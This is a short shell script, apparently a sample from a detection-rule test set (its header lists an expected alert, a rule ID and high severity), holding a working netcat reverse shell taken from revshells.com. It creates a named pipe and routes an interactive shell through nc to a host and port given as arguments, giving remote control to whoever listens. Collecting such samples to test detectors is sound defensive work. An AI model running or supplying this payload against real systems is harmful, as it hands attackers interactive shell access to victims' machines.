#!/bin/sh
# @file nc-mkfifo.sh
# @brief Sh reads a named pipe and writes to nc, which carries the bytes to and from the connection.
# @author Santiago Caicedo
#
# source: revshells.com, nc mkfifo
# mode: reverse-tcp
# needs: nc mkfifo
# expect: alert
# rule: R2
# severity: high

f=$(mktemp -u) || exit 1
mkfifo "$f" || exit 1
cat "$f" | sh -i 2>&1 | nc "$1" "$2" > "$f"
rm -f "$f"
